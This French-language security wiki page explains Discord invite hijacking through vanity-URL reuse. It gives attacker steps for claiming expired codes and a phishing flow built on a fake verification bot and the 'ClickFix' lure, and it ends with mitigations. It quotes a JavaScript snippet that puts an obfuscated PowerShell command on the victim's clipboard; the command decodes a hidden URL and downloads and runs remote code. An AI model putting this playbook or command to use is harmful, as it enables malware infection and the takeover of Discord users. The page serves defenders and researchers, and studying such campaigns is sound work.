# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Détournement d’invitations Discord

{{#include ../../banners/hacktricks-training.md}}

Le détournement d’invitations Discord exploite les règles de réutilisation des liens personnalisés : un code d’invitation temporaire expiré, ou un code permanent supprimé composé uniquement de lettres minuscules et de chiffres, peut être enregistré comme lien personnalisé sur un serveur bénéficiant du niveau 3 de boost. Un lien personnalisé peut également devenir disponible lorsque son serveur d’origine perd son boost de niveau 3 ; pour une invitation temporaire en majuscules, un attaquant peut préenregistrer la forme personnalisée en minuscules alors que l’invitation standard reste active, mais la redirection ne commence qu’après l’expiration de cette invitation.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Types d’invitations et risques de détournement

Le risque observé varie selon le type d’invitation :<sup>[[1]](#references)[[2]](#references)</sup>

| Type d’invitation           | Peut-elle être détournée ? | Condition / commentaires                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Lien d’invitation temporaire | ✅          | Après expiration, le code redevient disponible et peut être enregistré comme URL personnalisée par un serveur bénéficiant d’un boost. |
| Lien d’invitation permanent | ⚠️          | S’il est supprimé et composé uniquement de lettres minuscules et de chiffres, le code peut redevenir disponible.        |
| Lien personnalisé    | ✅          | Si le serveur d’origine perd son boost de niveau 3, son invitation personnalisée devient disponible pour un nouvel enregistrement.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Étapes d’exploitation

1. Reconnaissance
   - Surveillez les sources publiques (forums, réseaux sociaux, chaînes Telegram) pour repérer les liens d’invitation correspondant au format `discord.gg/{code}` ou `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Recueillez les codes d’invitation qui vous intéressent (temporaires ou personnalisés).<sup>[[1]](#references)</sup>
2. Préenregistrement
   - Créez ou utilisez un serveur Discord existant bénéficiant des privilèges de boost de niveau 3.<sup>[[1]](#references)[[2]](#references)</sup>
   - Dans **Paramètres du serveur → URL personnalisée**, essayez d’attribuer le code d’invitation ciblé. S’il est accepté, le serveur malveillant se réserve le code.<sup>[[1]](#references)</sup>
3. Activation du détournement
   - Pour les invitations temporaires, attendez que l’invitation d’origine expire (ou supprimez-la manuellement si vous contrôlez la source).<sup>[[1]](#references)</sup>
   - Pour les codes contenant des majuscules, la variante en minuscules peut être revendiquée immédiatement, mais la redirection ne s’active qu’après l’expiration.<sup>[[1]](#references)</sup>
4. Redirection silencieuse
   - Une fois le détournement actif, les utilisateurs qui visitent l’ancien lien sont redirigés sans interruption vers le serveur contrôlé par l’attaquant.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Scénario d’hameçonnage via un serveur Discord

1. Limitez les salons du serveur pour que seul un salon **#verify** soit visible.<sup>[[1]](#references)</sup>
2. Déployez un bot (par exemple, **Safeguard#0786**) qui invite les nouveaux venus à s’authentifier via OAuth2.<sup>[[1]](#references)</sup>
3. Le bot redirige les utilisateurs vers un site d’hameçonnage (par exemple, `captchaguard.me`) sous prétexte d’une étape de CAPTCHA ou de vérification.<sup>[[1]](#references)</sup>
4. Mettez en œuvre l’astuce UX **ClickFix** :<sup>[[1]](#references)</sup>
   - Affichez un message indiquant que le CAPTCHA ne fonctionne pas.
   - Demandez aux utilisateurs d’ouvrir la boîte de dialogue **Win+R** , d’y coller une commande PowerShell préchargée, puis d’appuyer sur Entrée.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Exemple d’injection dans le presse-papiers avec ClickFix

La campagne utilisait JavaScript pour copier une commande PowerShell malveillante dans le presse-papiers :<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Cette approche évite les téléchargements directs de fichiers et exploite des éléments d’interface familiers pour réduire la méfiance des utilisateurs.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Mesures d’atténuation

- Privilégiez les liens d’invitation permanents et veillez à ce que le code contienne au moins une majuscule ; les codes permanents supprimés qui contiennent des majuscules ne peuvent pas être réutilisés comme liens personnalisés.<sup>[[1]](#references)</sup>
- Renouvelez régulièrement les codes d’invitation et révoquez les anciens liens.
- Surveillez le statut de boost du serveur Discord et les revendications d’URL personnalisées.<sup>[[1]](#references)[[2]](#references)</sup>
- Apprenez aux utilisateurs à vérifier l’authenticité des serveurs et à éviter d’exécuter des commandes collées depuis le presse-papiers.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [De la confiance à la menace : des invitations Discord détournées utilisées pour diffuser des logiciels malveillants en plusieurs étapes](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Lien d’invitation personnalisé – Assistance Discord](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
